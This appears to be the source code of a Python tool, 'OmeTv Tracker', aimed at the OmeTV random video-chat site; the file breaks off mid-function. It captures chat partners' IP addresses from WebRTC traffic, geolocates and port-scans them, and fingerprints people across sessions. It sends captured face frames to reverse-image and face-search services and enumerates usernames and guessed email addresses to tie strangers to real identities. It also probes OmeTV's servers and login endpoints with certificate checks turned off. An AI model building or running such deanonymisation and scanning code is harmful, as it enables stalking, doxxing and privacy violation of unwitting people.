#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
OmeTv Tracker v1.0.0
====================
Boite a outils OSINT / C-SINT pour sessions OmeTV, autonome, un seul .exe.

Architecture:
  [navigateur ome.tv]
      |  console hook (RTCPeerConnection + ICE + SDP + frames + audio)
      v
  [serveur local 127.0.0.1:8765]  ->  store JSON  ->  enrichissement  ->  pivots
      |                                  |
      v                                  v
  [UI web locale]                  [sessions/ frames/ audio/ reports/]

Aucune dependance externes: stdlib Python uniquement.
Build: pyinstaller --onefile --name OmeTvTracker ometv_tracker.py
"""

import argparse
import base64
import hashlib
import http.server
import ipaddress
import json
import math
import os
import random
import re
import socket
import ssl
import string
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import webbrowser
import zlib
from urllib.parse import urlsplit

VERSION = "1.0.0"
DEFAULT_PORT = 8765
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# --------------------------------------------------------------------------- #
#  Paths
# --------------------------------------------------------------------------- #


def _writable(path):
    try:
        os.makedirs(path, exist_ok=True)
        probe = os.path.join(path, ".w")
        with open(probe, "w", encoding="utf-8") as fh:
            fh.write("x")
        os.remove(probe)
        return True
    except OSError:
        return False


def data_root():
    if getattr(sys, "frozen", False):
        base = os.path.dirname(sys.executable)
    else:
        base = os.path.dirname(os.path.abspath(__file__))
    cand = os.path.join(base, "ometv_data")
    if _writable(cand):
        return cand
    alt = os.path.join(os.environ.get("LOCALAPPDATA", os.path.expanduser("~")), "OmeTvTracker")
    os.makedirs(alt, exist_ok=True)
    return alt


ROOT = data_root()
DIRS = {k: os.path.join(ROOT, k) for k in
        ("sessions", "frames", "audio", "reports", "cache")}
for _d in DIRS.values():
    os.makedirs(_d, exist_ok=True)

# --------------------------------------------------------------------------- #
#  Small helpers
# --------------------------------------------------------------------------- #


def now_iso():
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.localtime())


def stamp():
    return time.strftime("%Y%m%d-%H%M%S", time.localtime())


def atomic_json(path, obj):
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        json.dump(obj, fh, indent=2, ensure_ascii=False)
    os.replace(tmp, path)


def load_json(path, default):
    try:
        with open(path, "r", encoding="utf-8") as fh:
            return json.load(fh)
    except (OSError, ValueError):
        return default


def http_json(url, timeout=8, headers=None, data=None, method=None):
    hdrs = {"User-Agent": UA, "Accept": "application/json"}
    if headers:
        hdrs.update(headers)
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
        raw = resp.read(2_000_000)
        return json.loads(raw.decode("utf-8", "replace"))


def is_private_ip(ip):
    try:
        addr = ipaddress.ip_address(ip)
    except ValueError:
        return False
    return addr.is_private or addr.is_loopback or addr.is_link_local or addr.is_reserved


def valid_ip(ip):
    try:
        ipaddress.ip_address(ip)
        return True
    except ValueError:
        return False


# --------------------------------------------------------------------------- #
#  STUN (RFC 5389) - decouverte des serveurs et lecture d'adresses
# --------------------------------------------------------------------------- #

STUN_MAGIC = 0x2112A442

STUN_ATTRS = {
    0x0001: "MAPPED-ADDRESS", 0x0006: "USERNAME", 0x0008: "MESSAGE-INTEGRITY",
    0x0009: "ERROR-CODE", 0x000A: "UNKNOWN-ATTRIBUTES", 0x0020: "XOR-MAPPED-ADDRESS",
    0x8022: "SOFTWARE", 0x8023: "ALTERNATE-SERVER", 0x8028: "FINGERPRINT",
    0x8029: "ICE-CONTROLLED", 0x802A: "ICE-CONTROLLING",
}


def stun_binding_request():
    txid = os.urandom(12)
    return struct.pack("!HHI", 0x0001, 0, STUN_MAGIC) + txid, txid


def _stun_read_addr(val, txid):
    if len(val) < 8:
        return None, None
    family = val[1]
    port = struct.unpack("!H", val[2:4])[0] ^ (STUN_MAGIC >> 16)
    if family == 0x01:
        key = struct.pack("!I", STUN_MAGIC)
        raw = bytes(a ^ b for a, b in zip(val[4:8], key))
        return socket.inet_ntop(socket.AF_INET, raw), port
    if family == 0x02 and len(val) >= 20:
        key = struct.pack("!I", STUN_MAGIC) + txid
        raw = bytes(a ^ b for a, b in zip(val[4:20], key))
        return socket.inet_ntop(socket.AF_INET6, raw), port
    return None, port


def stun_parse(data, txid=None):
    if len(data) < 20:
        return {"error": "short"}
    mtype, mlen, magic = struct.unpack("!HHI", data[:8])
    if magic != STUN_MAGIC:
        return {"error": "bad magic"}
    resp = {"type": mtype, "length": mlen, "attributes": {}}
    off, end = 20, min(20 + mlen, len(data))
    while off + 4 <= end:
        atype, alen = struct.unpack("!HH", data[off:off + 4])
        val = data[off + 4:off + 4 + alen]
        name = STUN_ATTRS.get(atype, "0x%04x" % atype)
        if name in ("XOR-MAPPED-ADDRESS", "MAPPED-ADDRESS"):
            ip, port = _stun_read_addr(val, txid or data[8:20])
            resp["attributes"][name] = {"ip": ip, "port": port}
        elif name in ("SOFTWARE", "USERNAME"):
            resp["attributes"][name] = val.decode("utf-8", "replace")
        elif name == "ERROR-CODE" and len(val) >= 4:
            resp["attributes"][name] = {"code": val[2] & 0x07 * 100 + val[3]}
        else:
            resp["attributes"][name] = val.hex()
        off += 4 + alen + ((4 - alen % 4) % 4)
    return resp


def stun_probe(host, port=3478, timeout=3.0):
    try:
        ip = socket.gethostbyname(host)
    except OSError as exc:
        return {"ok": False, "host": host, "error": "dns: %s" % exc}
    pkt, txid = stun_binding_request()
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.settimeout(timeout)
            sock.sendto(pkt, (ip, port))
            data, addr = sock.recvfrom(4096)
    except OSError as exc:
        return {"ok": False, "host": host, "ip": ip, "error": str(exc)}
    info = stun_parse(data, txid)
    info.update({"ok": True, "host": host, "ip": ip, "responder": addr[0], "port": port})
    return info


# --------------------------------------------------------------------------- #
#  ICE / SDP
# --------------------------------------------------------------------------- #

CAND_RE = re.compile(
    r"candidate:(\S+)\s+(\d+)\s+(\S+)\s+(\d+)\s+(\S+)\s+(\d+)\s+typ\s+(\S+)(.*)$"
)
RADDR_RE = re.compile(r"\braddr\s+(\S+)")
RPORT_RE = re.compile(r"\brport\s+(\d+)")


def parse_candidate(line, origin="remote"):
    line = line.strip()
    if line.startswith("a="):
        line = line[2:]
    if not line.startswith("candidate:"):
        return None
    match = CAND_RE.search(line)
    if not match:
        return None
    foundation, comp, transport, prio, addr, port, ctype, tail = match.groups()
    raddr = RADDR_RE.search(tail)
    rport = RPORT_RE.search(tail)
    entry = {
        "raw": line,
        "foundation": foundation,
        "component": int(comp),
        "transport": transport.lower(),
        "priority": int(prio),
        "address": addr,
        "port": int(port),
        "type": ctype,
        "origin": origin,
    }
    if raddr:
        entry["related_address"] = raddr.group(1)
    if rport:
        entry["related_port"] = int(rport.group(1))
    entry["scope"] = (
        "mdns" if entry["address"].endswith(".local")
        else "lan" if is_private_ip(entry["address"])
        else "wan" if valid_ip(entry["address"])
        else "host"
    )
    entry["ip"] = entry["address"] if entry["scope"] in ("lan", "wan") else None
    return entry


def parse_sdp(sdp, origin="remote"):
    out = []
    for raw in sdp.splitlines():
        entry = parse_candidate(raw, origin)
        if entry:
            out.append(entry)
    for match in re.finditer(r"^c=IN IP[46] (\S+)", sdp, re.M):
        ip = match.group(1)
        if valid_ip(ip):
            out.append({"raw": "c=" + ip, "address": ip, "ip": ip, "port": 0,
                        "type": "connection", "transport": "sdp", "origin": origin,
                        "foundation": "", "component": 0, "priority": 0,
                        "scope": "lan" if is_private_ip(ip) else "wan"})
    return out


def session_fingerprint(candidates):
    """Empreinte stable par pair: retrouve la meme personne sur deux sessions."""
    peer = sorted({(c.get("address"), c.get("port")) for c in candidates
                   if isinstance(c, dict) and c.get("ip") and c.get("origin", "").startswith("remote")})
    if not peer:
        return None
    blob = json.dumps(peer, sort_keys=True)
    return hashlib.sha256(blob.encode()).hexdigest()[:16]


# --------------------------------------------------------------------------- #
#  Enrichissement IP
# --------------------------------------------------------------------------- #

GEO_CACHE = os.path.join(DIRS["cache"], "geo.json")
GEO_FIELDS = ("status,message,country,countryCode,region,regionName,city,zip,lat,lon,"
              "timezone,isp,org,as,asname,reverse,mobile,proxy,hosting,query")


class Geo:
    def __init__(self):
        self.lock = threading.Lock()
        self.cache = load_json(GEO_CACHE, {})
        self.self_ip = None
        self.last_call = 0.0

    def save(self):
        with self.lock:
            atomic_json(GEO_CACHE, self.cache)

    def discover_self_ip(self):
        for url in ("https://api.ipify.org?format=json", "https://ipwho.is/"):
            try:
                data = http_json(url, timeout=6)
                ip = data.get("ip")
                if ip and valid_ip(ip):
                    self.self_ip = ip
                    return ip
            except Exception:
                continue
        return None

    def lookup(self, ip, force=False):
        if not valid_ip(ip):
            return {"error": "ip invalide"}
        with self.lock:
            if not force and ip in self.cache:
                return self.cache[ip]
        result = {"ip": ip, "private": is_private_ip(ip)}

        if is_private_ip(ip):
            result.update({"country": "LAN", "isp": "reseau interne",
                           "org": "reseau interne", "note": "adresse locale / mDNS"})
        else:
            try:
                data = http_json("http://ip-api.com/json/%s?fields=%s" % (ip, GEO_FIELDS), timeout=8)
                if data.get("status") == "success":
                    data.pop("status", None)
                    result.update(data)
            except Exception as exc:
                result["ipapi_error"] = str(exc)

            if "country" not in result:
                try:
                    alt = http_json("https://ipwho.is/%s" % ip, timeout=8)
                    if alt.get("success"):
                        result.update({
                            "country": alt.get("country"), "countryCode": alt.get("country_code"),
                            "regionName": alt.get("region"), "city": alt.get("city"),
                            "lat": alt.get("latitude"), "lon": alt.get("longitude"),
                            "timezone": (alt.get("timezone") or {}).get("id"),
                            "isp": (alt.get("connection") or {}).get("isp"),
                            "org": (alt.get("connection") or {}).get("org"),
                            "as": (alt.get("connection") or {}).get("asn"),
                        })
                except Exception as exc:
                    result["ipwho_error"] = str(exc)

            try:
                ptr = socket.gethostbyaddr(ip)[0]
                result["rdns"] = ptr
            except OSError:
                result["rdns"] = None

        with self.lock:
            self.cache[ip] = result
        return result


GEO = Geo()


def reverse_dns(ip, timeout=3.0):
    """PTR inverse. Retourne None si le resolver ne sait pas — ce n'est pas une erreur."""
    if not valid_ip(ip):
        return None
    old = socket.getdefaulttimeout()
    try:
        socket.setdefaulttimeout(timeout)
        return socket.gethostbyaddr(ip)[0]
    except (OSError, socket.herror, socket.gaierror):
        return None
    finally:
        socket.setdefaulttimeout(old)

PIVOT_TEMPLATES = [
    ("ip-api (carte)", "https://ip-api.com/#{ip}"),
    ("ipinfo", "https://ipinfo.io/{ip}"),
    ("Shodan host", "https://www.shodan.io/host/{ip}"),
    ("Censys", "https://search.censys.io/hosts/{ip}"),
    ("FOFA", "https://en.fofa.info/result?qbase64={fofa_b64}"),
    ("GreyNoise", "https://viz.greynoise.io/ip/{ip}"),
    ("AbuseIPDB", "https://www.abuseipdb.com/check/{ip}"),
    ("BGP.he.net", "https://bgp.he.net/ip/{ip}"),
    ("SecurityTrails", "https://securitytrails.com/list/ip/{ip}"),
    ("Google Maps", "https://www.google.com/maps/place/{ip}"),
    ("Street View", "https://www.google.com/maps/@?api=1&map_action=pano&viewpoint={ll}"),
    ("Wikimapia", "https://wikimapia.org/#lat={lat}&lon={lon}&z=18"),
    ("IPLeak test", "https://ipleak.net/"),
]


def build_pivots(ip):
    lat = GEO.cache.get(ip, {}).get("lat")
    lon = GEO.cache.get(ip, {}).get("lon")
    ll = "%s,%s" % (lat, lon) if lat and lon else ""
    fofa_q = base64.urlsafe_b64encode(('ip="%s"' % ip).encode()).decode().rstrip("=")
    out = []
    for name, tmpl in PIVOT_TEMPLATES:
        try:
            url = tmpl.format(ip=ip, ll=ll, lat=lat, lon=lon, fofa_b64=fofa_q)
        except (KeyError, IndexError):
            continue
        out.append({"name": name, "url": url})
    return out


def infer_client(codecs):
    """Devinette de la pile navigateur a partir des codecs negocies. Inference, pas certitude."""
    if not codecs:
        return None
    blob = " ".join(codecs).upper()
    if "AV1" in blob and "VP9" in blob:
        return "Chromium recent (AV1 + VP9)"
    if "VP9" in blob and "VP8" in blob:
        return "Chromium ou Firefox"
    if "H264" in blob and "VP8" not in blob:
        return "Safari / iOS probable"
    if "VP8" in blob and "VP9" not in blob:
        return "navigateur ancien ou mobile"
    return "pile inconnue"


def port_scan(ip, timeout=0.9):
    ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 993, 995,
             1723, 3306, 3389, 5060, 5061, 8080, 8443, 8888, 9001]
    results, lock = [], threading.Lock()

    def probe(port):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(timeout)
                if sock.connect_ex((ip, port)) == 0:
                    with lock:
                        results.append(port)
        except OSError:
            pass

    threads = []
    for port in ports:
        t = threading.Thread(target=probe, args=(port,), daemon=True)
        t.start()
        threads.append(t)
        if len(threads) % 16 == 0:
            for h in threads:
                h.join(timeout)
            threads = []
    for h in threads:
        h.join(timeout)
    return sorted(set(results))


# --------------------------------------------------------------------------- #
#  OSINT - reverse image, usernames, emails, telephones
# --------------------------------------------------------------------------- #

def _multipart(fields, files):
    boundary = "----OmeTvTracker" + "".join(random.choices(string.hexdigits.lower(), k=20))
    body = bytearray()
    for key, val in fields.items():
        body += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n"
                 % (boundary, key, val)).encode()
    for key, filename, ctype, payload in files:
        body += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                 "Content-Type: %s\r\n\r\n" % (boundary, key, filename, ctype)).encode()
        body += payload + b"\r\n"
    body += ("--%s--\r\n" % boundary).encode()
    return bytes(body), "multipart/form-data; boundary=" + boundary


def reverse_image(path):
    """Envoie la frame a Yandex puis Google Lens. Retourne les URLs de resultats."""
    with open(path, "rb") as fh:
        payload = fh.read()
    name = os.path.basename(path)
    out = {"file": name, "size": len(payload), "engines": []}

    # Yandex: POST multipart, la reponse porte cbirId -> URL de resultats
    try:
        req_json = urllib.parse.quote(json.dumps(
            {"blocks": [{"block": "b-page_type_search-by-image__link"}]}))
        body, ctype = _multipart({"upfile": "image"}, [("upfile", name, "image/png", payload)])
        req = urllib.request.Request(
            "https://yandex.com/images/search?rpt=imageview&format=json&request=" + req_json,
            data=body, headers={"User-Agent": UA, "Content-Type": ctype,
                                "Accept": "*/*", "Referer": "https://yandex.com/images/"})
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        with urllib.request.urlopen(req, timeout=30, context=ctx) as resp:
            data = json.loads(resp.read(300_000).decode("utf-8", "replace"))
        blocks = data.get("blocks") or []
        params = (blocks[0] if blocks else {}).get("params") or {}
        cbir = params.get("cbirId") or params.get("cbir_id")
        if cbir:
            out["engines"].append({
                "engine": "yandex",
                "url": "https://yandex.com/images/search?rpt=imageview&cbir_id=" + urllib.parse.quote(str(cbir)),
                "original": params.get("originalImageUrl"),
            })
        else:
            out["engines"].append({"engine": "yandex", "error": "pas de cbirId"})
    except Exception as exc:
        out["engines"].append({"engine": "yandex", "error": str(exc)})

    # Google Lens: POST multipart, cookie SOCS pour sauter l'ecran de consentement
    try:
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k):
                return None

        body, ctype = _multipart({}, [("encoded_image", name, "image/png", payload)])
        req = urllib.request.Request(
            "https://lens.google.com/v3/upload?stcs=%d" % int(time.time()),
            data=body, headers={"User-Agent": UA, "Content-Type": ctype,
                                "Cookie": "SOCS=CAI", "Accept": "*/*"})
        opener = urllib.request.build_opener(NoRedirect)
        location = ""
        try:
            resp = opener.open(req, timeout=30)
            location = resp.headers.get("Location", "") or ""
        except urllib.error.HTTPError as exc:
            location = exc.headers.get("Location", "") or ""
        if location.startswith("/"):
            location = "https://lens.google.com" + location
        if location:
            out["engines"].append({"engine": "google_lens", "url": location})
        else:
            out["engines"].append({"engine": "google_lens", "error": "pas de redirection"})
    except Exception as exc:
        out["engines"].append({"engine": "google_lens", "error": str(exc)})

    # TinEye / Bing: pas d'upload anonyme fiable -> recherche par URL si hebergee
    out["manual"] = [
        {"name": "TinEye (upload manuel)", "url": "https://tineye.com/"},
        {"name": "PimEyes", "url": "https://pimeyes.com/en"},
        {"name": "FaceCheck.ID", "url": "https://facecheck.id/"},
    ]
    return out


USERNAME_SITES = [
    ("GitHub", "https://github.com/{u}", ["Not Found"]),
    ("GitLab", "https://gitlab.com/{u}", ["Page not found"]),
    ("Reddit", "https://www.reddit.com/user/{u}/about.json", []),
    ("Instagram", "https://www.instagram.com/{u}/", ["Sorry, this page"]),
    ("TikTok", "https://www.tiktok.com/@{u}", ["Couldn't find this account"]),
    ("Pinterest", "https://www.pinterest.com/{u}/", ["User not found"]),
    ("Twitch", "https://www.twitch.tv/{u}", ["page not found"]),
    ("YouTube", "https://www.youtube.com/@{u}", ["This page isn't available"]),
    ("Steam", "https://steamcommunity.com/id/{u}", ["The specified profile could not be found"]),
    ("Telegram", "https://t.me/{u}", []),
    ("Snapchat", "https://www.snapchat.com/add/{u}", []),
    ("Spotify", "https://open.spotify.com/user/{u}", ["Page not found"]),
    ("SoundCloud", "https://soundcloud.com/{u}", ["We can't find that page"]),
    ("Medium", "https://medium.com/@{u}", ["404"]),
    ("DeviantArt", "https://www.deviantart.com/{u}", ["not found"]),
    ("VK", "https://vk.com/{u}", ["Page not found"]),
    ("OK", "https://ok.ru/{u}", []),
    ("Patreon", "https://www.patreon.com/{u}", ["Page not found"]),
    ("Keybase", "https://keybase.io/{u}", ["not found"]),
    ("Mastodon", "https://mastodon.social/@{u}", ["The page you are looking for"]),
    ("Bluesky", "https://bsky.app/profile/{u}.bsky.social", ["This account has not been found"]),
    ("Roblox", "https://www.roblox.com/users/profile?username={u}", []),
    ("Xbox", "https://xboxgamertag.com/search/{u}", ["not found"]),
    ("Hacker News", "https://news.ycombinator.com/user?id={u}", []),
]


def username_enum(username, timeout=7):
    username = username.strip().lstrip("@")
    if not re.fullmatch(r"[A-Za-z0-9._-]{1,40}", username):
        return {"error": "pseudo invalide"}
    results, lock = [], threading.Lock()
    sem = threading.Semaphore(8)

    def check(site, tmpl, markers):
        with sem:
            url = tmpl.format(u=urllib.parse.quote(username))
            entry = {"site": site, "url": url, "status": None, "verdict": "?"}
            try:
                req = urllib.request.Request(url, headers={
                    "User-Agent": UA, "Accept": "text/html,application/json,*/*",
                    "Accept-Language": "en-US,en;q=0.9"})
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
                    body = resp.read(120_000).decode("utf-8", "replace").lower()
                    entry["status"] = resp.status
                    missing = any(m.lower() in body for m in markers)
                    # le pseudo doit apparaitre dans la page : sans ca, tout site
                    # qui repond 200 sur n'importe quelle URL passe pour un hit.
                    named = username.lower() in body
                    if missing:
                        entry["verdict"] = "absent"
                    elif named:
                        entry["verdict"] = "present"
                    else:
                        entry["verdict"] = "ambigu"
            except urllib.error.HTTPError as exc:
                entry["status"] = exc.code
                entry["verdict"] = "absent" if exc.code in (404, 410) else "bloque"
            except Exception as exc:
                entry["verdict"] = "erreur"
                entry["error"] = type(exc).__name__
            with lock:
                results.append(entry)

    threads = [threading.Thread(target=check, args=(s, t, m), daemon=True)
               for s, t, m in USERNAME_SITES]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout + 2)
    results.sort(key=lambda r: (r["verdict"] != "present", r["site"]))
    return {"username": username, "results": results}


EMAIL_DOMAINS = ["gmail.com", "outlook.com", "hotmail.fr", "yahoo.com", "icloud.com",
                 "protonmail.com", "live.fr", "orange.fr", "free.fr", "laposte.net"]

SEPARATORS = ["", ".", "_", "-"]


def email_permutations(first, last, domains=None):
    f = re.sub(r"[^a-z]", "", first.lower())
    l = re.sub(r"[^a-z]", "", last.lower())
    if not f:
        return {"error": "prenom vide"}
    domains = domains or EMAIL_DOMAINS
    locals_ = set()
    for sep in SEPARATORS:
        locals_.add(f + sep + l)
        locals_.add(f[0] + sep + l)
        locals_.add(f + sep + l[0])
        locals_.add(l + sep + f)
        locals_.add(l + sep + f[0])
    locals_.update({f, f + l[0], f[0] + l})
    out = []
    for domain in domains:
        for local in sorted(x for x in locals_ if x):
            out.append("%s@%s" % (local, domain))
    return {"first": first, "last": last, "count": len(out), "candidates": out}


def email_check(email):
    email = email.strip().lower()
    if not re.fullmatch(r"[^@\s]+@[^@\s]+\.[a-z]{2,}", email):
        return {"error": "email invalide"}
    digest = hashlib.md5(email.encode()).hexdigest()
    out = {"email": email, "gravatar_hash": digest, "gravatar": None, "pivots": []}
    try:
        req = urllib.request.Request(
            "https://www.gravatar.com/avatar/%s?d=404" % digest, headers={"User-Agent": UA})
        with urllib.request.urlopen(req, timeout=8) as resp:
            out["gravatar"] = "present" if resp.status == 200 else "absent"
    except urllib.error.HTTPError as exc:
        out["gravatar"] = "absent" if exc.code == 404 else "erreur %d" % exc.code
    except Exception as exc:
        out["gravatar"] = "erreur %s" % type(exc).__name__
    out["pivots"] = [
        {"name": "Gravatar profil", "url": "https://www.gravatar.com/%s" % digest},
        {"name": "Have I Been Pwned", "url": "https://haveibeenpwned.com/account/" + urllib.parse.quote(email)},
        {"name": "Google dork", "url": 'https://www.google.com/search?q="%s"' % urllib.parse.quote(email)},
        {"name": "GitHub code search", "url": "https://github.com/search?q=%s&type=code" % urllib.parse.quote(email)},
    ]
    return out


# domaines ou une boite personnelle est plausible, du plus courant au plus rare.
# Le controle Gravatar coute une requete par candidat : on plafonne.
IDENTITY_DOMAINS = ["gmail.com", "outlook.com", "hotmail.fr", "yahoo.com", "icloud.com",
                    "orange.fr", "free.fr", "laposte.net", "protonmail.com", "live.fr"]
IDENTITY_MAX_CHECKS = 24


def identity_resolve(first=None, last=None, pseudo=None, domains=None):
    """Du visage au compte : pseudo -> plateformes, nom -> boites plausibles.

    Ce que ca produit est une liste de candidats, pas des identites. Le seul
    signal dur est Gravatar : un avatar existant prouve que la boite est
    utilisee avec ce service, pas qu'elle appartient a la personne en face.
    Le rapport classe donc chaque ligne par nature et par fiabilite."""
    out = {"first": (first or "").strip() or None,
           "last": (last or "").strip() or None,
           "pseudo": (pseudo or "").strip().lstrip("@") or None,
           "platforms": [], "candidates": [], "checked": [], "verified": [],
           "summary": {}}
    jobs = []

    if out["pseudo"]:
        try:
            enum = username_enum(out["pseudo"])
            hits = [r for r in (enum.get("results") or []) if r.get("verdict") == "present"]
            out["platforms"] = hits
            out["summary"]["plateformes_presentes"] = len(hits)
        except Exception as exc:
            out["summary"]["plateformes_erreur"] = type(exc).__name__

    if out["first"] and out["last"]:
        try:
            perm = email_permutations(out["first"], out["last"], domains or IDENTITY_DOMAINS)
            cands = perm.get("candidates") or []
            out["candidates"] = cands
            out["summary"]["candidats"] = len(cands)
            f = re.sub(r"[^a-z]", "", out["first"].lower())
            l = re.sub(r"[^a-z]", "", out["last"].lower())
            priority = (f + "." + l, f + l, f[0] + l, f + l[0], f + "_" + l,
                        l + "." + f, l + f, f + "." + l[0])
            ranked = [c for c in cands
                      if c.split("@")[0] in priority][:IDENTITY_MAX_CHECKS]
            lock = threading.Lock()

            def probe(address):
                try:
                    result = email_check(address)
                except Exception:
                    return
                with lock:
                    jobs.append(result)

            threads = [threading.Thread(target=probe, args=(c,), daemon=True) for c in ranked]
            for t in threads:
                t.start()
            for t in threads:
                t.join(12)
            out["checked"] = jobs
            out["verified"] = [r for r in jobs if r.get("gravatar") == "present"]
            out["summary"]["verifiees_gravatar"] = len(out["verified"])
        except Exception as exc:
            out["summary"]["candidats_erreur"] = type(exc).__name__

    out["summary"].setdefault("verifiees_gravatar", 0)
    out["summary"].setdefault("candidats", 0)
    out["summary"].setdefault("plateformes_presentes", 0)
    return out


PHONE_PIVOTS = [
    ("Truecaller", "https://www.truecaller.com/search/fr/{n}"),
    ("Sync.me", "https://sync.me/search/?number={n}"),
    ("NumLookup", "https://www.numlookup.com/?number={n}"),
    ("Google", "https://www.google.com/search?q=%22{n}%22"),
    ("WhatsApp wa.me", "https://wa.me/{n}"),
    ("Telegram", "https://t.me/+{n}"),
]


def phone_pivots(number):
    digits = re.sub(r"[^\d+]", "", number)
    return {"number": digits, "pivots": [
        {"name": n, "url": t.format(n=urllib.parse.quote(digits))} for n, t in PHONE_PIVOTS]}


# --------------------------------------------------------------------------- #
#  Recon OmeTV - ce que les serveurs exposent vraiment
# --------------------------------------------------------------------------- #

RECON_HOSTS = [
    "ome.tv", "www.ome.tv", "api.ome.tv", "ws.ome.tv", "wss.ome.tv",
    "rtc.ome.tv", "stun.ome.tv", "turn.ome.tv", "coturn.ome.tv",
    "chat.ome.tv", "static.ome.tv", "cdn.ome.tv", "media.ome.tv",
    "socket.ome.tv", "gateway.ome.tv", "relay.ome.tv", "turn1.ome.tv",
    "point-of-entry.com", "video-delivery.x-point-of-entry.com",
    "stun.l.google.com",
]

RECON_TLS = ["ome.tv", "www.ome.tv", "point-of-entry.com"]


def recon_host(host):
    entry = {"host": host}
    try:
        infos = socket.getaddrinfo(host, None)
        addrs = sorted({i[4][0] for i in infos})
        entry["dns"] = addrs
    except OSError:
        entry["dns"] = []
        entry["error"] = "NXDOMAIN"
        return entry

    ip = entry["dns"][0]
    if valid_ip(ip) and not is_private_ip(ip):
        entry["geo"] = GEO.lookup(ip)
    try:
        entry["ptr"] = socket.gethostbyaddr(ip)[0]
    except OSError:
        entry["ptr"] = None

    for scheme in ("https",):
        url = "%s://%s/" % (scheme, host)
        try:
            req = urllib.request.Request(url, headers={"User-Agent": UA},
                                         method="GET")
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with urllib.request.urlopen(req, timeout=8, context=ctx) as resp:
                entry["http_status"] = resp.status
                entry["server"] = resp.headers.get("Server")
                entry["powered_by"] = resp.headers.get("X-Powered-By")
                entry["location"] = resp.headers.get("Location")
                entry["content_type"] = resp.headers.get("Content-Type")
                entry["cf_ray"] = resp.headers.get("cf-ray")
                body = resp.read(40_000).decode("utf-8", "replace")
                title = re.search(r"<title[^>]*>(.*?)</title>", body, re.I | re.S)
                entry["title"] = title.group(1).strip()[:120] if title else None
                if entry.get("location"):
                    entry["redirect_target"] = entry["location"]
        except urllib.error.HTTPError as exc:
            entry["http_status"] = exc.code
        except Exception as exc:
            entry["http_error"] = type(exc).__name__

    if host in RECON_TLS:
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with socket.create_connection((host, 443), timeout=8) as raw:
                with ctx.wrap_socket(raw, server_hostname=host) as tls:
                    cert = tls.getpeercert()
                    entry["tls"] = {
                        "version": tls.version(),
                        "cipher": tls.cipher()[0] if tls.cipher() else None,
                        "subject": dict(x[0] for x in cert.get("subject", [])) if cert else None,
                        "issuer": dict(x[0] for x in cert.get("issuer", [])) if cert else None,
                        "san": [x[1] for x in cert.get("subjectAltName", [])] if cert else None,
                        "not_after": cert.get("notAfter") if cert else None,
                    }
        except Exception as exc:
            entry["tls_error"] = type(exc).__name__

    for port in (3478, 5349):
        probe = stun_probe(host, port)
        if probe.get("ok"):
            entry.setdefault("stun", []).append(probe)
    return entry


def run_recon():
    report = {"ts": now_iso(), "hosts": []}
    for host in RECON_HOSTS:
        report["hosts"].append(recon_host(host))
    path = os.path.join(DIRS["reports"], "recon_%s.json" % stamp())
    atomic_json(path, report)
    report["path"] = path
    return report


# --------------------------------------------------------------------------- #
#  Surface d'authentification — ce qu'OmeTV accepte comme moyen de connexion
# --------------------------------------------------------------------------- #

AUTH_HOSTS = ["https://ome.tv", "https://www.ome.tv", "https://point-of-entry.com"]

AUTH_PATHS = [
    "/api/auth/providers", "/api/auth/config", "/api/auth", "/api/login",
    "/api/config", "/api/version", "/api/health", "/api/status",
    "/api/user/me", "/api/users/me", "/api/profile", "/api/v1/config",
    "/api/v1/auth/providers", "/health", "/status", "/robots.txt",
]

AUTH_MARKERS = {
    "facebook": ("facebook", "fb-login", "fbconnect"),
    "google": ("accounts.google", "google-signin", "gsi/client", "google_id"),
    "apple": ("appleid", "sign in with apple", "apple_id"),
    "vk": ("vk.com", "vkontakte", "vk_id"),
    "ok": ("ok.ru", "odnoklassniki"),
    "instagram": ("instagram.com", "ig_id"),
    "tiktok": ("tiktok.com", "tt_id"),
    "telegram": ("telegram", "tg_id"),
    "discord": ("discord.com", "discord_id"),
    "email": ("email", "mail", "password"),
    "phone": ("phone", "sms", "telephone"),
}


def _http_probe(url, timeout=6):
    try:
        req = urllib.request.Request(url, headers={
            "User-Agent": UA, "Accept": "application/json,text/html,*/*",
            "Accept-Language": "fr-FR,fr;q=0.9,en;q=0.8", "Origin": "https://ome.tv",
            "Referer": "https://ome.tv/"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read(120_000)
            return {"status": resp.status,
                    "mime": resp.headers.get("Content-Type"),
                    "len": len(body),
                    "snippet": body[:400].decode("utf-8", "replace")}
    except urllib.error.HTTPError as exc:
        return {"status": exc.code, "mime": exc.headers.get("Content-Type"),
                "len": 0, "snippet": exc.read(200).decode("utf-8", "replace")}
    except Exception as exc:
        return {"status": None, "error": type(exc).__name__}


def auth_surface(userid=None):
    """Carte reelle de ce que leur backend expose comme connexion.

    Deux volets : les methodes d'authentification presentes dans le client, et
    les endpoints qui repondent. `userid` (le notre, capture en clair) permet de
    tester s'il existe une route de profil publique — si elle existe, elle sert
    aussi pour l'UserId du pair."""
    report = {"ts": now_iso(), "providers": {}, "endpoints": [], "pages": {}}

